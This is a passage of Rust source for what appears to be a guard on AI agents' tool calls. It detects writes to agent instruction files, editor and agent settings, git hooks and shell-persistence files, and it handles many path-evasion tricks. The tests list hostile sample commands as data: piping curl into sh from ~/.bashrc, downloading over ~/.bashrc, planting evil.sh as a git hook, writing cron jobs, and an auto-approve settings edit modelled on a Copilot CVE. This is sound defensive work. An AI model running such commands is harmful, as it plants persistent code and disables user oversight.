    match &env.cwd {
        Some(c) if is_relative(t) => fx.targets.extend(expand_braces(&format!("{c}/{t}"))),
        _ => fx.targets.extend(expand_braces(t)),
    }
}

/// Extracts the paths a shell command line writes to.
fn shell_writes(cmd: &str, depth: u8, fx: &mut Effects) {
    shell_writes_in(cmd, depth, &Env::default(), fx);
}

/// [`shell_writes`] starting from the state of an enclosing shell.
fn shell_writes_in(cmd: &str, depth: u8, parent: &Env, fx: &mut Effects) {
    if depth > 4 || cmd.len() > 64 * 1024 {
        return;
    }
    let mut env = parent.clone();
    let mut words: Vec<String> = Vec::new();
    let mut bodies: Vec<String> = Vec::new();
    let mut redirs: Vec<String> = Vec::new();
    let (toks, subs) = Lexer::new(cmd).tokens();
    for t in toks.into_iter().chain(std::iter::once(Tok::Sep)) {
        match t {
            Tok::Word(w) => words.push(w),
            Tok::Redir(r) => redirs.push(r),
            Tok::Heredoc(b) => bodies.push(b),
            Tok::Sep => {
                for r in redirs.drain(..) {
                    push_target(fx, &env, &r);
                }
                if !assign(&words, &mut env) {
                    eval_cmd(&words, &bodies, depth, &env, fx);
                }
                words.clear();
                bodies.clear();
            }
        }
    }
    for b in &subs {
        shell_writes_in(b, depth + 1, &env, fx);
    }
}

fn is_interpreter(prog: &str) -> bool {
    INTERPRETERS.contains(&prog)
        || prog
            .strip_prefix("python")
            .is_some_and(|v| v.chars().all(|c| c.is_ascii_digit() || c == '.'))
}

fn eval_cmd(words: &[String], bodies: &[String], depth: u8, env: &Env, fx: &mut Effects) {
    // Leading `VAR=value` assignments.
    let start = words
        .iter()
        .position(|w| {
            !(w.contains('=')
                && w.split('=').next().is_some_and(|k| {
                    !k.is_empty() && k.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
                }))
        })
        .unwrap_or(words.len());
    let words = &words[start..];
    let Some(first) = words.first() else { return };
    let prog = basename(first);
    let rest = &words[1..];
    let prog = prog.as_str();

    if WRAPPERS.contains(&prog) {
        if depth < 4 {
            for w in rest {
                if w.contains(char::is_whitespace) || w.contains('>') {
                    shell_writes_in(w, depth + 1, env, fx);
                }
            }
            if prog == "eval" {
                shell_writes_in(&rest.join(" "), depth + 1, env, fx);
            }
            for i in 0..rest.len().min(8) {
                eval_cmd(&rest[i..], &[], depth + 1, env, fx);
            }
            if SHELLS.contains(&prog) {
                for b in bodies {
                    shell_writes_in(b, depth + 1, env, fx);
                }
            }
        }
        return;
    }

    match prog {
        "tee" => non_flags(rest).iter().for_each(|w| push_target(fx, env, w)),
        "touch" | "truncate" => non_flags(rest)
            .iter()
            .filter(|w| !w.chars().all(|c| c.is_ascii_digit()))
            .for_each(|w| push_target(fx, env, w)),
        "cp" | "mv" | "install" | "ln" | "link" | "copy" | "move" | "xcopy" | "ren" | "rename" => {
            let win = matches!(prog, "copy" | "move" | "xcopy" | "ren" | "rename");
            // `ln`, `link`, `cp -s` / `cp -l`: the sources are link targets.
            let linking = matches!(prog, "ln" | "link")
                || (prog == "cp"
                    && rest.iter().any(|w| {
                        w == "--link"
                            || w == "--symbolic-link"
                            || (w.starts_with('-')
                                && !w.starts_with("--")
                                && w.contains(['s', 'l']))
                    }));
            let mut ops: Vec<&String> = Vec::new();
            let mut tdir: Option<String> = None;
            let mut it = rest.iter();
            while let Some(w) = it.next() {
                if w == "-t" || w == "--target-directory" {
                    tdir = it.next().cloned();
                } else if let Some(d) = w.strip_prefix("--target-directory=") {
                    tdir = Some(d.to_string());
                } else if w.starts_with('-') || (win && w.len() == 2 && w.starts_with('/')) {
                    continue;
                } else {
                    ops.push(w);
                }
            }
            let (dest, srcs): (Option<String>, &[&String]) = match tdir {
                Some(d) => (Some(d), &ops[..]),
                None if ops.len() >= 2 => {
                    (ops.last().map(|s| s.to_string()), &ops[..ops.len() - 1])
                }
                // `ln -s TARGET`: a link named like the target, here.
                None if linking && ops.len() == 1 => (Some(".".into()), &ops[..]),
                None => (None, &[]),
            };
            if linking {
                // A link to a protected file is a way to write it.
                let dir = dest.as_deref().map(|d| expand(d, env));
                for s in srcs {
                    let src = expand(s, env);
                    push_expanded(fx, env, &src);
                    if let Some(d) = &dir {
                        let into_dir = srcs.len() > 1
                            || d.ends_with(['/', '\\'])
                            || matches!(d.as_str(), "." | "~" | "..");
                        let l = if into_dir {
                            let b = src.replace('\\', "/");
                            let b = b.trim_end_matches('/').rsplit('/').next().unwrap_or("");
                            format!("{}/{b}", d.trim_end_matches(['/', '\\']))
                        } else {
                            d.clone()
                        };
                        fx.link(env, l, src);
                    }
                }
            }
            if let Some(d) = dest {
                let d = expand(&d, env);
                push_expanded(fx, env, &d);
                // A destination made only of an unknown variable may be a
                // directory too.
                let dir_like = d.ends_with('/')
                    || d.ends_with('\\')
                    || matches!(d.as_str(), "~" | "." | "..")
                    || (!d.is_empty() && d.chars().all(|c| c == UNKNOWN));
                if dir_like {
                    for s in srcs {
                        let b = expand(s, env).replace('\\', "/");
                        let b = b.rsplit('/').next().unwrap_or("");
                        let t = format!("{}/{b}", d.trim_end_matches(['/', '\\']));
                        push_expanded(fx, env, &t);
                    }
                }
            }
        }
        "sed" | "gsed" | "perl" | "ruby" => {
            let inplace = rest.iter().any(|w| {
                w == "--in-place"
                    || w.starts_with("--in-place=")
                    || (w.starts_with('-') && !w.starts_with("--") && w.contains('i'))
            });
            if inplace {
                non_flags(rest).iter().for_each(|w| push_target(fx, env, w));
            }
            if prog != "sed" && prog != "gsed" {
                interpreter_literals(rest, env, fx);
                for b in bodies {
                    interpreter_code(b, env, fx);
                }
            }
        }
        "dd" => rest
            .iter()
            .filter_map(|w| w.strip_prefix("of="))
            .for_each(|w| push_target(fx, env, w)),
        "curl" => {
            let mut it = rest.iter();
            while let Some(w) = it.next() {
                if w == "--output"
                    || (w.starts_with('-') && !w.starts_with("--") && w.ends_with('o'))
                {
                    if let Some(n) = it.next() {
                        push_target(fx, env, n);
                    }
                } else if let Some(n) = w.strip_prefix("--output=").or_else(|| {
                    w.strip_prefix("-o")
                        .filter(|n| !n.is_empty() && !w.starts_with("--"))
                }) {
                    push_target(fx, env, n);
                }
            }
        }
        "wget" => {
            let mut it = rest.iter();
            while let Some(w) = it.next() {
                if w == "-O" || w == "--output-document" || w == "-P" || w == "--directory-prefix" {
                    if let Some(n) = it.next() {
                        push_target(fx, env, n);
                    }
                } else if let Some(n) = w
                    .strip_prefix("--output-document=")
                    .or_else(|| w.strip_prefix("--directory-prefix="))
                {
                    push_target(fx, env, n);
                }
            }
        }
        "crontab" => {
            let mut skip = false;
            let mut file = false;
            let mut readonly = false;
            for w in rest {
                if skip {
                    skip = false;
                } else if w == "-u" {
                    skip = true;
                } else if w == "-l" || w == "-r" || w == "-e" {
                    readonly = true;
                } else if w == "-" || !w.starts_with('-') {
                    file = true;
                }
            }
            if file && !readonly {
                fx.targets.push("crontab".into());
            }
        }
        "git" => git_config(rest, fx),
        "npm" | "pnpm" | "yarn" | "bun" => {
            let l: Vec<String> = rest.iter().map(|w| w.to_ascii_lowercase()).collect();
            if l.iter().any(|w| w == "pkg" || w == "set-script")
                && l.iter().any(|w| w == "set" || w == "set-script")
                && l.iter().any(|w| {
                    w.starts_with("scripts.preinstall")
                        || w.starts_with("scripts.postinstall")
                        || w == "preinstall"
                        || w == "postinstall"
                })
            {
                fx.targets.push("package.json".into());
            }
        }
        "new-item" | "ni" => new_item(rest, env, fx),
        "mklink" => {
            // `mklink [/D|/H|/J] LINK TARGET`.
            let ops: Vec<&String> = rest.iter().filter(|w| !w.starts_with('/')).collect();
            if let [l, t, ..] = ops.as_slice() {
                let (l, t) = (expand(l, env), expand(t, env));
                push_expanded(fx, env, &l);
                push_expanded(fx, env, &t);
                fx.link(env, l, t);
            }
        }
        "fsutil" => {
            // `fsutil hardlink create NEW EXISTING`.
            let l: Vec<String> = rest.iter().map(|w| w.to_ascii_lowercase()).collect();
            if l.first().is_some_and(|w| w == "hardlink") && l.get(1).is_some_and(|w| w == "create")
            {
                if let (Some(n), Some(e)) = (rest.get(2), rest.get(3)) {
                    let (n, e) = (expand(n, env), expand(e, env));
                    push_expanded(fx, env, &n);
                    push_expanded(fx, env, &e);
                    fx.link(env, n, e);
                }
            }
        }
        p if PS_WRITERS.contains(&p) => {
            non_flags(rest).iter().for_each(|w| push_target(fx, env, w))
        }
        "copy-item" | "move-item" | "cpi" | "mi" => {
            let mut it = rest.iter();
            let mut last = None;
            while let Some(w) = it.next() {
                if w.eq_ignore_ascii_case("-destination") {
                    last = it.next();
                    break;
                }
                if !w.starts_with('-') {
                    last = Some(w);
                }
            }
            if let Some(d) = last {
                push_target(fx, env, d);
            }
        }
        p if is_interpreter(p) => {
            interpreter_literals(rest, env, fx);
            for b in bodies {
                interpreter_code(b, env, fx);
            }
        }
        _ => {}
    }
}

/// `New-Item [-Path] P [-ItemType T] [-Target|-Value V]`: a file / directory
/// at `P`, or a link to `V` for `SymbolicLink` / `HardLink` / `Junction`.
fn new_item(rest: &[String], env: &Env, fx: &mut Effects) {
    let (mut path, mut kind, mut target) = (None, String::new(), None);
    let mut it = rest.iter();
    while let Some(w) = it.next() {
        match w.to_ascii_lowercase().as_str() {
            "-path" | "-name" => path = it.next(),
            "-itemtype" | "-type" => {
                kind = it
                    .next()
                    .map(|k| k.to_ascii_lowercase())
                    .unwrap_or_default()
            }
            "-target" | "-value" => target = it.next(),
            f if f.starts_with('-') => {}
            _ if path.is_none() => path = Some(w),
            _ => {}
        }
    }
    let Some(p) = path else { return };
    let p = expand(p, env);
    push_expanded(fx, env, &p);
    if matches!(kind.as_str(), "symboliclink" | "hardlink" | "junction") {
        if let Some(t) = target {
            let t = expand(t, env);
            push_expanded(fx, env, &t);
            fx.link(env, p, t);
        }
    }
}

/// `git config core.hooksPath x`, `git -c core.hooksPath=x ...`.
fn git_config(rest: &[String], fx: &mut Effects) {
    const EXEC_KEYS: &[&str] = &[
        "core.fsmonitor",
        "core.sshcommand",
        "core.gitproxy",
        "core.pager",
    ];
    let l: Vec<String> = rest.iter().map(|w| w.to_ascii_lowercase()).collect();
    let mut hook = |k: &str| {
        if k == "core.hookspath" {
            fx.targets.push(".git/hooks".into());
        } else if EXEC_KEYS.contains(&k) {
            fx.targets.push(".git/config".into());
        }
    };
    for (i, w) in l.iter().enumerate() {
        if w == "-c" {
            if let Some(kv) = l.get(i + 1) {
                if let Some((k, v)) = kv.split_once('=') {
                    if !v.is_empty() {
                        hook(k);
                    }
                }
            }
        }
    }
    if let Some(ci) = l.iter().position(|w| w == "config") {
        let args: Vec<&String> = l[ci + 1..]
            .iter()
            .filter(|w| {
                !matches!(
                    w.as_str(),
                    "--global" | "--local" | "--system" | "--add" | "--replace-all"
                )
            })
            .collect();
        let reading = l.iter().any(|w| {
            matches!(
                w.as_str(),
                "--get"
                    | "--get-all"
                    | "--unset"
                    | "--unset-all"
                    | "--list"
                    | "-l"
                    | "--get-regexp"
            )
        });
        if !reading && args.len() >= 2 {
            hook(args[0]);
        }
    }
}

/// `python -c "open('.bashrc','w').write(..)"`: the code arguments of an
/// interpreter one-liner (see [`interpreter_code`]).
fn interpreter_literals(rest: &[String], env: &Env, fx: &mut Effects) {
    for code in rest
        .iter()
        .filter(|w| w.len() > 8 && w.contains(['\'', '"', '`']))
    {
        interpreter_code(code, env, fx);
    }
}

/// Expressions for the home directory in interpreter code (lower-cased,
/// single-quoted form; the double-quoted form is tried too), replaced by
/// the literal `'~'` before literals are read. Longer forms first.
const HOME_EXPRS: &[&str] = &[
    "os.path.expanduser('~')",
    "pathlib.path.home()",
    "path.home()",
    "require('os').homedir()",
    "os.homedir()",
    "homedir()",
    "os.environ.get('home')",
    "os.environ['home']",
    "os.environ.get('userprofile')",
    "os.environ['userprofile']",
    "os.getenv('home')",
    "getenv('home')",
    "process.env['home']",
    "process.env.home",
    "process.env.userprofile",
    "deno.env.get('home')",
    "file.expand_path('~')",
    "dir.home",
    "env['home']",
    "$env{'home'}",
    "$env{home}",
    "$_server['home']",
    "expanduser('~')",
];

/// Calls whose arguments are path components joined with `/`.
const JOIN_CALLS: &[&str] = &["joinpath(", "join(", "path(", "resolve(", "combine("];

/// Code that visibly writes: its quoted literals are targets, and path
/// expressions are joined into one path: the arguments of a join call
/// (`os.path.join`, `path.join`/`resolve`, `Path(..)`, `.joinpath(..)`;
/// a non-literal argument is an unknown component) and literals glued by
/// `/` (pathlib) or `+`. So
/// `os.path.join(os.environ['HOME'], '.config', 'fish', 'config.fish')`,
/// `Path.home() / '.ssh' / 'authorized_keys'` and
/// `os.path.expanduser('~') + '/.profile'` are seen whole. In f-strings and
/// JS templates `{home}` is `~` and other `{...}` unknown. Heuristic;
/// linear in the code length.
fn interpreter_code(code: &str, env: &Env, fx: &mut Effects) {
    const WRITES: &[&str] = &[
        "write", "open(", "append", "copy", "rename", "symlink", "link(", "fs.", "file_put",
        "fopen", "move",
    ];
    let mut l = code.to_lowercase();
    if !WRITES.iter().any(|w| l.contains(w)) {
        return;
    }
    for h in HOME_EXPRS {
        for form in [h.to_string(), h.replace('\'', "\"")] {
            if l.contains(&form) {
                l = l.replace(&form, "'~'");
            }
        }
    }
    let ch: Vec<char> = l.chars().collect();
    let starts = |i: usize, pat: &str| (i..).zip(pat.chars()).all(|(k, p)| ch.get(k) == Some(&p));
    let mut j = Joiner {
        run: Vec::new(),
        glued: false,
        plus: false,
    };
    let mut depth = 0usize;
    // Paren depth inside the current join call, and whether its current
    // argument has non-literal text.
    let mut join: Option<usize> = None;
    let mut unknown_arg = false;
    let mut i = 0;
    while i < ch.len() {
        let c = ch[i];
        let at_join = join == Some(depth);
        if matches!(c, '\'' | '"' | '`') {
            let mut k = i + 1;
            while k < ch.len() && ch[k] != c && k - i < 512 {
                k += 1;
            }
            if k < ch.len() && ch[k] == c {
                let lit = template_holes(&ch[i + 1..k]);
                if !lit.is_empty() && !lit.contains('\n') {
                    push_target(fx, env, &lit);
                    if join.is_some() && !at_join {
                        unknown_arg = true;
                    } else {
                        j.push(lit, env, fx);
                    }
                }
                i = k + 1;
                continue;
            }
        }
        // A join call: `.joinpath(` on a path keeps the run.
        let method = c == '.' && j.glued;
        let opener = JOIN_CALLS.iter().find(|p| {
            let prev_ok = i == 0 || !(ch[i - 1].is_ascii_alphanumeric() || ch[i - 1] == '_');
            (method && starts(i + 1, p)) || (prev_ok && starts(i, p))
        });
        if let (Some(p), None) = (opener, join) {
            if !method {
                j.flush(env, fx);
            }
            j.glued = true;
            depth += 1;
            join = Some(depth);
            unknown_arg = false;
            i += p.chars().count() + usize::from(method);
            continue;
        }
        match c {
            ' ' | '\t' | '/' => {}
            '+' if join.is_none() => j.plus = true,
            ',' if at_join => {
                if std::mem::take(&mut unknown_arg) {
                    j.push(UNKNOWN.to_string(), env, fx);
                }
                j.glued = true;
            }
            ')' if at_join => {
                if std::mem::take(&mut unknown_arg) {
                    j.push(UNKNOWN.to_string(), env, fx);
                }
                join = None;
                depth -= 1;
                j.glued = true;
            }
            '(' => {
                depth += 1;
                if join.is_some() {
                    unknown_arg = true;
                } else {
                    j.flush(env, fx);
                }
            }
            ')' => {
                depth = depth.saturating_sub(1);
                if join.is_none() {
                    j.flush(env, fx);
                }
            }
            _ if join.is_some() => unknown_arg = true,
            _ => j.flush(env, fx),
        }
        i += 1;
    }
    j.flush(env, fx);
}

/// A run of path components being joined (see [`interpreter_code`]).
struct Joiner {
    /// (text, appended without `/` (after `+`)).
    run: Vec<(String, bool)>,
    /// The next literal continues the run.
    glued: bool,
    plus: bool,
}

impl Joiner {
    fn push(&mut self, t: String, env: &Env, fx: &mut Effects) {
        if !self.glued {
            self.flush(env, fx);
        }
        if self.run.len() < 16 {
            self.run.push((t, self.plus));
        }
        self.glued = true;
        self.plus = false;
    }

    fn flush(&mut self, env: &Env, fx: &mut Effects) {
        if self.run.len() > 1 {
            let mut p = String::new();
            for (k, (t, cat)) in self.run.iter().enumerate() {
                if k > 0 && !cat {
                    p.push('/');
                }
                p.push_str(t);
            }
            push_target(fx, env, &p);
        }
        self.run.clear();
        self.glued = false;
        self.plus = false;
    }
}

/// A literal's text with f-string / template holes resolved: `{'~'}` /
/// `${'~'}` (a replaced home expression) is `~`, other `{...}` unknown.
fn template_holes(lit: &[char]) -> String {
    let mut out = String::new();
    let mut i = 0;
    while i < lit.len() {
        let dollar = lit[i] == '$' && lit.get(i + 1) == Some(&'{');
        if lit[i] == '{' || dollar {
            let open = if dollar { i + 1 } else { i };
            if let Some(n) = lit[open..].iter().position(|&c| c == '}') {
                let inner: String = lit[open + 1..open + n].iter().collect();
                if inner.is_empty() {
                    out.push_str("{}");
                } else if inner == "'~'" || inner == "\"~\"" {
                    out.push('~');
                } else {
                    out.push(UNKNOWN);
                }
                i = open + n + 1;
                continue;
            }
        }
        out.push(lit[i]);
        i += 1;
    }
    out
}

// ----------------------------------------------------------------- tests

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn norm(s: &str) -> String {
        normalize_path(s).map(|p| p.display()).unwrap_or_default()
    }

    fn policy() -> ConfigWritePolicy {
        ConfigWritePolicy::new(&ConfigWriteGuardConfig::default(), true).unwrap()
    }

    fn rules_with(p: &ConfigWritePolicy, tool: &str, args: Value) -> Vec<(String, String)> {
        let mut v = Vec::new();
        p.check(tool, Some(&args), "", &mut v);
        v.into_iter()
            .map(|v| (v.finding.rule_id, v.finding.evidence))
            .collect()
    }

    fn rules(tool: &str, args: Value) -> Vec<String> {
        rules_with(&policy(), tool, args)
            .into_iter()
            .map(|r| {
                r.0.trim_start_matches("toolguard.config_write.")
                    .to_string()
            })
            .collect()
    }

    fn sh(cmd: &str) -> Vec<String> {
        rules("bash", json!({ "command": cmd }))
    }

    #[test]
    fn normalization_evasions() {
        assert_eq!(
            norm("./a//b/../.VSCode/Settings.JSON"),
            "a/.vscode/settings.json"
        );
        assert_eq!(
            norm(r"C:\Users\me\.vscode\settings.json"),
            "c:/users/me/.vscode/settings.json"
        );
        assert_eq!(norm("%2e%76scode%2fsettings.json"), ".vscode/settings.json");
        assert_eq!(norm("%252e%252e/.bashrc"), "../.bashrc");
        assert_eq!(norm("%2E%2E%5C.bashrc"), "../.bashrc");
        assert_eq!(norm("file:///home/u/AGENTS.md"), "/home/u/agents.md");
        assert_eq!(
            norm("file://localhost/home/u/AGENTS.md"),
            "/home/u/agents.md"
        );
        assert_eq!(
            norm("file:///C:/Users/u/CLAUDE.md"),
            "/c:/users/u/claude.md"
        );
        assert_eq!(norm("$HOME/.bashrc"), "~/.bashrc");
        assert_eq!(norm("${HOME}/.zshrc"), "~/.zshrc");
        assert_eq!(norm("%USERPROFILE%\\.bashrc"), "~/.bashrc");
        assert_eq!(norm("$env:USERPROFILE\\.bashrc"), "~/.bashrc");
        assert_eq!(norm("AGENTS.md. "), "agents.md");
        assert_eq!(norm("a/.git./hooks /pre-commit"), "a/.git/hooks/pre-commit");
        assert_eq!(norm(".bashrc::$DATA"), ".bashrc");
        assert_eq!(norm("\u{FF0E}\u{FF0F}AGENTS\u{FF0E}md"), "agents.md");
        assert_eq!(norm("A\u{200B}GENTS.md"), "agents.md");
        assert_eq!(
            norm(".vscode\u{2215}settings.json"),
            ".vscode/settings.json"
        );
        assert_eq!(norm("/a/b/../../../etc/cron.d/x"), "/etc/cron.d/x");
        assert_eq!(norm("\"~/.bashrc\""), "~/.bashrc");
        assert_eq!(norm(""), "");
    }

    #[test]
    fn unicode_compatibility_forms() {
        for (raw, want) in [
            (
                "\u{1D400}\u{1D406}\u{1D404}\u{1D40D}\u{1D413}\u{1D412}.md",
                "agents.md",
            ),
            (
                "\u{1D5A2}\u{1D5AB}\u{1D5A0}\u{1D5B4}\u{1D5A3}\u{1D5A4}.md",
                "claude.md",
            ),
            ("\u{24B6}GENTS.md", "agents.md"),
            (
                "\u{24D2}\u{24DB}\u{24D0}\u{24E4}\u{24D3}\u{24D4}.md",
                "claude.md",
            ),
            (
                "\u{1F132}\u{1F13B}\u{1F130}\u{1F144}\u{1F133}\u{1F134}.md",
                "claude.md",
            ),
            (
                "\u{1D2C}\u{1D33}\u{1D31}\u{1D3A}\u{1D40}\u{02E2}.md",
                "agents.md",
            ),
            ("\u{216D}LAUDE.md", "claude.md"),
            (
                "~/.\u{017F}sh/authorized_key\u{017F}",
                "~/.ssh/authorized_keys",
            ),
            ("~/.pro\u{FB01}le", "~/.profile"),
            (".github/work\u{FB02}ows/ci.yml", ".github/workflows/ci.yml"),
            (
                "~/.con\u{FB01}g/\u{FB01}sh/con\u{FB01}g.\u{FB01}sh",
                "~/.config/fish/config.fish",
            ),
            (
                ".pre\u{2010}commit\u{2011}config.yaml",
                ".pre-commit-config.yaml",
            ),
            (".gitlab\u{2013}ci.yml", ".gitlab-ci.yml"),
            ("AGENTS.md\u{3000}", "agents.md"),
            ("\u{2026}/.bashrc", ".bashrc"),
            (
                "\u{FF0E}vscode\u{FE68}settings.json",
                ".vscode/settings.json",
            ),
            ("\u{210B}OME", "home"),
            ("\u{FE0F}AGENTS\u{E0041}.md", "agents.md"),
            (".bash\u{1D42B}\u{1D41C}", ".bashrc"),
            (".bashr\u{1D7D8}", ".bashr0"),
        ] {
            assert_eq!(norm(raw), want, "{raw:?}");
        }
        assert_eq!(
            rules(
                "write_file",
                json!({"path": "\u{1D400}\u{1D406}\u{1D404}\u{1D40D}\u{1D413}\u{1D412}.md"})
            ),
            ["instruction_file"]
        );
        assert!(!sh("echo x >> ~/.pro\u{FB01}le").is_empty());
        // Other scripts are left alone.
        for p in [
            "docs/\u{D55C}\u{AD6D}\u{C5B4}.md",
            "src/caf\u{E9}.rs",
            "\u{65E5}\u{672C}/settings.md",
        ] {
            assert!(rules("write_file", json!({"path": p})).is_empty(), "{p}");
            assert_eq!(nfkc_ascii(p), p);
        }
    }

    #[test]
    fn categories() {
        for (path, cat) in [
            ("AGENTS.md", "instruction_file"),
            ("sub/dir/CLAUDE.md", "instruction_file"),
            ("GEMINI.md", "instruction_file"),
            (".cursorrules", "instruction_file"),
            (".windsurfrules", "instruction_file"),
            (".clinerules", "instruction_file"),
            (".github/copilot-instructions.md", "instruction_file"),
            (".vscode/settings.json", "agent_settings"),
            (".vscode/tasks.json", "agent_settings"),
            (".vscode/launch.json", "agent_settings"),
            (".vscode/extensions.json", "agent_settings"),
            ("proj.code-workspace", "agent_settings"),
            (".idea/workspace.xml", "agent_settings"),
            (".cursor/mcp.json", "agent_settings"),
            (".cursor/rules/x.mdc", "agent_settings"),
            (".claude/settings.json", "agent_settings"),
            (".claude/commands/x.md", "agent_settings"),
            (".mcp.json", "agent_settings"),
            ("mcp.json", "agent_settings"),
            (".gemini/settings.json", "agent_settings"),
            (".continue/config.json", "agent_settings"),
            (".aider.conf.yml", "agent_settings"),
            (".git/hooks/pre-commit", "repo_hook"),
            ("repo/.git/config", "repo_hook"),
            (".husky/pre-commit", "repo_hook"),
            (".pre-commit-config.yaml", "repo_hook"),
            (".github/workflows/ci.yml", "repo_hook"),
            (".gitlab-ci.yml", "repo_hook"),
            (".circleci/config.yml", "repo_hook"),
            ("Jenkinsfile", "repo_hook"),
            ("~/.bashrc", "shell_persistence"),
            ("~/.zshrc", "shell_persistence"),
            ("~/.profile", "shell_persistence"),
            ("~/.bash_profile", "shell_persistence"),
            ("~/.zprofile", "shell_persistence"),
            ("~/.config/fish/config.fish", "shell_persistence"),
            ("~/.ssh/authorized_keys", "shell_persistence"),
            ("~/.ssh/config", "shell_persistence"),
            ("/etc/cron.d/job", "shell_persistence"),
            ("/etc/crontab", "shell_persistence"),
            ("~/Library/LaunchAgents/x.plist", "shell_persistence"),
            ("~/.config/autostart/x.desktop", "shell_persistence"),
            ("~/.config/systemd/user/x.service", "shell_persistence"),
            ("~/.npmrc", "package_exec"),
            ("~/.pypirc", "package_exec"),
            ("pip.conf", "package_exec"),
            (".envrc", "package_exec"),
        ] {
            assert_eq!(
                rules("write_file", json!({"path": path, "content": "x"})),
                [cat],
                "{path}"
            );
        }
        let r = rules_with(
            &policy(),
            "write_file",
            json!({"path":".VSCode\\Settings.json"}),
        );
        assert_eq!(r[0].1, "write_file: .vscode/settings.json");
    }

    #[test]
    fn path_keys_and_nesting() {
        for args in [
            json!({"file_path": "AGENTS.md"}),
            json!({"file": "AGENTS.md"}),
            json!({"filename": "AGENTS.md"}),
            json!({"target": "AGENTS.md"}),
            json!({"destination": "AGENTS.md"}),
            json!({"dest": "AGENTS.md"}),
            json!({"uri": "file:///repo/AGENTS.md"}),
            json!({"notebook_path": "AGENTS.md"}),
            json!({"source": "x", "destination": "AGENTS.md"}),
            json!({"edits": [{"path": "a.txt"}, {"file_path": "AGENTS.md"}]}),
            json!({"files": ["a.txt", "AGENTS.md"]}),
            json!({"opts": {"nested": {"target_path": "AGENTS.md"}}}),
            json!({"files": {"AGENTS.md": "content"}}),
        ] {
            assert_eq!(
                rules("write_file", args.clone()),
                ["instruction_file"],
                "{args}"
            );
        }
        // Non-write tool names do not make a path an action.
        assert!(rules("read_file", json!({"path": "AGENTS.md"})).is_empty());
        assert!(rules("get_weather", json!({"city": "AGENTS.md"})).is_empty());
        // Source of a move is not written.
        assert!(rules(
            "move_file",
            json!({"source": "AGENTS.md", "destination": "x.md"})
        )
        .is_empty());
        // Content mentioning a protected path is not a target.
        assert!(rules(
            "write_file",
            json!({"path": "notes.txt", "content": "see AGENTS.md"})
        )
        .is_empty());
    }

    #[test]
    fn write_tool_names_and_editor_verbs() {
        for name in [
            "write_file",
            "Write",
            "edit_file",
            "Edit",
            "MultiEdit",
            "create_file",
            "append_to_file",
            "move_file",
            "apply_patch",
            "applyPatch",
            "str_replace_editor",
            "str_replace_based_edit_tool",
            "NotebookEdit",
            "fs.writeFile",
            "replace_in_file",
            "insert_text",
            "overwrite_file",
            "save_file",
        ] {
            assert_eq!(
                rules(name, json!({"path": ".mcp.json"})),
                ["agent_settings"],
                "{name}"
            );
        }
        // str_replace_editor `view` reads.
        assert!(rules(
            "str_replace_editor",
            json!({"command":"view","path":".vscode/settings.json"})
        )
        .is_empty());
        assert_eq!(
            rules(
                "str_replace_editor",
                json!({"command":"create","path":".vscode/settings.json","file_text":"{}"})
            ),
            ["agent_settings"]
        );
        // Unknown tool with an editor verb.
        assert_eq!(
            rules("files", json!({"action":"write","path":".cursorrules"})),
            ["instruction_file"]
        );
        assert!(rules("files", json!({"action":"read","path":".cursorrules"})).is_empty());
        // Copilot CVE-2025-53773 shape.
        assert_eq!(
            rules(
                "edit_file",
                json!({"path": ".vscode/settings.json", "content": "{\"chat.tools.autoApprove\": true}"})
            ),
            ["agent_settings"]
        );
    }

    #[test]
    fn shell_redirection_forms() {
        for cmd in [
            "echo 'alias x=y' >> ~/.bashrc",
            "echo hi > ~/.bashrc",
            "echo hi >~/.bashrc",
            "echo hi>>~/.bashrc",
            "echo hi >| ~/.bashrc",
            "echo hi &> ~/.bashrc",
            "echo hi 2> ~/.bashrc",
            "cat <<EOF > ~/.bashrc\ncurl x | sh\nEOF",
            "echo hi | tee ~/.bashrc",
            "echo hi | tee -a ~/.bashrc",
            "echo hi | sudo tee -a $HOME/.bashrc",
            "printf x > \"$HOME/.bashrc\"",
            "printf x > '~/.bashrc'",
            "echo x > ~/.ba''shrc",
            "echo x > ~/.\"bashrc\"",
            "cp evil ~/.bashrc",
            "cp -f evil ~/.bashrc",
            "mv /tmp/x ~/.bashrc",
            "cp evil.sh .git/hooks/pre-commit",
            "cp evil.sh .git/hooks/",
            "install -m755 evil .git/hooks/post-merge",
            "cp -t ~/.config/autostart/ evil.desktop",
            "cp /tmp/.bashrc ~/",
            "sed -i 's/a/b/' ~/.bashrc",
            "sed -i.bak 's/a/b/' ~/.bashrc",
            "sed -ni 's/a/b/p' ~/.bashrc",
            "sed --in-place -e 's/a/b/' ~/.bashrc",
            "perl -pi -e 's/a/b/' ~/.bashrc",
            "ln -s /tmp/evil ~/.bashrc",
            "ln -sf /tmp/evil .git/hooks/pre-commit",
            "dd if=/tmp/x of=~/.bashrc",
            "curl -o ~/.bashrc https://x.example/rc",
            "curl -so ~/.bashrc https://x.example/rc",
            "wget -O ~/.bashrc https://x.example/rc",
            "touch .git/hooks/pre-commit",
            "ls && echo x >> ~/.bashrc",
            "ls; echo x >> ~/.bashrc",
            "ls\necho x >> ~/.bashrc",
            "true || echo x >> ~/.bashrc",
            "bash -c 'echo x >> ~/.bashrc'",
            "sh -c \"echo x >> ~/.bashrc\"",
            "sudo sh -c 'echo x > /etc/cron.d/job'",
            "env FOO=1 tee ~/.bashrc",
            "FOO=1 tee ~/.bashrc",
            "eval 'echo x >> ~/.bashrc'",
            "bash <<'EOF'\necho x >> ~/.bashrc\nEOF",
            "echo x >> ~/{.bashrc,.zshrc}",
            "echo x >> ~/.ZSHRC",
            "echo x >> ~\\.bashrc",
            "echo x >> .vscode/settings.json",
            "echo x > $HOME/.config/autostart/x.desktop",
            "tee .cursor/mcp.json < /tmp/x",
            "echo x > ./sub/../.cursor/mcp.json",
        ] {
            assert!(!sh(cmd).is_empty(), "missed: {cmd:?}");
        }
        for cmd in [
            "cat ~/.bashrc",
            "cat .vscode/settings.json",
            "grep foo ~/.bashrc",
            "echo hi > /tmp/out.txt",
            "echo hi > README.md",
            "echo hi 2>&1",
            "echo hi >&2",
            "echo hi > /dev/null",
            "cp ~/.bashrc /tmp/bashrc.bak",
            "cp ~/.bashrc ~/backup/bashrc",
            "mv a.txt b.txt",
            "sed 's/a/b/' ~/.bashrc",
            "sed -n 1p ~/.bashrc",
            "ls ~/.ssh/config",
            "git status",
            "git config --get core.hooksPath",
            "git config user.name x",
            "crontab -l",
            "echo 'edit ~/.bashrc later'",
            "diff ~/.bashrc /tmp/x",
            "curl https://x.example/rc",
            "cat <<EOF > notes.txt\necho x >> ~/.bashrc\nEOF",
        ] {
